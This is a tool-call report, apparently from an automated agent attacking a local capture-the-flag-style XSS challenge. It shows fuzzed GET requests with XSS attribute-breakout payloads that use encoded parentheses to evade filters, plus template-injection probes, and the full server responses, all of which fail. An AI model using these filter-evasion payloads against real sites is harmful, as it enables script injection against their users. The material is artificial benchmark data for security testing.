# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N3t6cz1QZF7SuKRQprZrHgn8T8
- **Identifier**: decode_and_template_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 1200
max-requests: 10
method: GET
query:
    name: '{{params(p)}}'
redirect-times: 3
regexp-match: 49|flag|Congratulations|Sorry
runtime_id: d026eddd-2366-494c-a5fc-6b239f6a97c4
timeout: 10
url: http://127.0.0.1:33076/page
variables:
    p:
        - x" onerror=alert%2528'XSS'%2529 x="
        - x" onerror=alert&#x28;'XSS'&#x29; x="
        - x" onerror=alert&lpar;'XSS'&rpar; x="
        - '{{7*7}}'
        - ${7*7}
        - '%s%s'
        - '{0}'
        - x" onerror=alert&#40;'XSS'&#41; x="
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 931,
      "duration_ms": 234,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=x%22+onerror%3Dalert%252528%27XSS%27%252529+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "49|flag|Congratulations|Sorry",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=x%22+onerror%3Dalert%252528%27XSS%27%252529+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 231,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 931\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert%2528'XSS'%2529 x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-688250847.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 931\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert%2528'XSS'%2529 x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1107,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%252528%27XSS%27%252529+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 933,
      "duration_ms": 259,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=x%22+onerror%3Dalert%26%23x28%3B%27XSS%27%26%23x29%3B+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "49|flag|Congratulations|Sorry",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=x%22+onerror%3Dalert%26%23x28%3B%27XSS%27%26%23x29%3B+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 241,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026#x28;'XSS'\u0026#x29; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2147140936.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026#x28;'XSS'\u0026#x29; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1109,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%23x28%3B%27XSS%27%26%23x29%3B+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 933,
      "duration_ms": 223,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=x%22+onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "49|flag|Congratulations|Sorry",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=x%22+onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 237,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026lpar;'XSS'\u0026rpar; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2588270918.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026lpar;'XSS'\u0026rpar; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1109,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 903,
      "duration_ms": 229,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%7B%7B7%2A7%7D%7D",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "49|flag|Congratulations|Sorry",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%7B%7B7%2A7%7D%7D HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 197,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 903\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"{{7*7}}\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-4164716287.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 903\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"{{7*7}}\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1079,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=%7B%7B7%2A7%7D%7D"
    },
    {
      "artifact_error": null,
      "body_size": 902,
      "duration_ms": 189,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%24%7B7%2A7%7D",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "49|flag|Congratulations|Sorry",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%24%7B7%2A7%7D HTTP/1.1\r\nHost: 127.0.0.1:33076\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 194,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 902\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"${7*7}\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-86601486.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text

... [truncated 4277 tokens, 50139 bytes and 684 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

3eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026#40;'XSS'\u0026#41; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2184833412.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sat, 05 Dec 2026 16:16:44 GMT\r\nContent-Length: 931\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss20.css\"\u003e\n            \u003ctitle\u003eDalgona - Star\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_star.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"x\" onerror=alert\u0026#40;'XSS'\u0026#41; x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1107,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B+x%3D%22"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-results-4199867308.txt",
  "request_completed_count": 8,
  "request_count": 8,
  "request_sent_count": 8,
  "response_received_count": 8,
  "status_code_distribution": {
    "200": 8
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 8 requests, concurrent=4 ===
[info] [3/8] http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B+x%3D%22 -> status=200, body=933 bytes, duration=223ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/8] http://127.0.0.1:33076/page?name=%7B%7B7%2A7%7D%7D -> status=200, body=903 bytes, duration=229ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/8] http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%252528%27XSS%27%252529+x%3D%22 -> status=200, body=931 bytes, duration=234ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/8] http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%23x28%3B%27XSS%27%26%23x29%3B+x%3D%22 -> status=200, body=933 bytes, duration=259ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/8] http://127.0.0.1:33076/page?name=%24%7B7%2A7%7D -> status=200, body=902 bytes, duration=189ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/8] http://127.0.0.1:33076/page?name=%7B0%7D -> status=200, body=899 bytes, duration=225ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/8] http://127.0.0.1:33076/page?name=%25s%25s -> status=200, body=900 bytes, duration=237ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/8] http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B+x%3D%22 -> status=200, body=931 bytes, duration=224ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-results-4199867308.txt
[info] === Batch Request Summary ===
Total: 8, Sent: 8, Responses: 8, Filtered: 0, Transport errors: 0
Status distribution: map[200:8]

--- Request #1 ---
URL: http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%252528%27XSS%27%252529+x%3D%22
Path: /page?name=x%22+onerror%3Dalert%252528%27XSS%27%252529+x%3D%22
HTTPS: false
Status: 200
Size: 931 bytes
Duration: 234ms
request #1 packet (preview):
GET /page?name=x%22+onerror%3Dalert%252528%27XSS%27%252529+x%3D%22 HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-688250847.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:16:44 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert%2528'XSS'%2529 x="">
                </form>
            </div>
        </div>
    </html>

Regexp Match: not found

--- Request #2 ---
URL: http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26%23x28%3B%27XSS%27%26%23x29%3B+x%3D%22
Path: /page?name=x%22+onerror%3Dalert%26%23x28%3B%27XSS%27%26%23x29%3B+x%3D%22
HTTPS: false
Status: 200
Size: 933 bytes
Duration: 259ms
request #2 packet (preview):
GET /page?name=x%22+onerror%3Dalert%26%23x28%3B%27XSS%27%26%23x29%3B+x%3D%22 HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2147140936.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:16:44 GMT
Content-Length: 933


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&#x28;'XSS'&#x29; x="">
                </form>
            </div>
        </div>
    </html>

Regexp Match: not found

--- Request #3 ---
URL: http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B+x%3D%22
Path: /page?name=x%22+onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B+x%3D%22
HTTPS: false
Status: 200
Size: 933 bytes
Duration: 223ms
request #3 packet (preview):
GET /page?name=x%22+onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B+x%3D%22 HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2588270918.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:16:44 GMT
Content-Length: 933


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&lpar;'XSS'&rpar; x="">
                </form>
            </div>
        </div>
    </html>

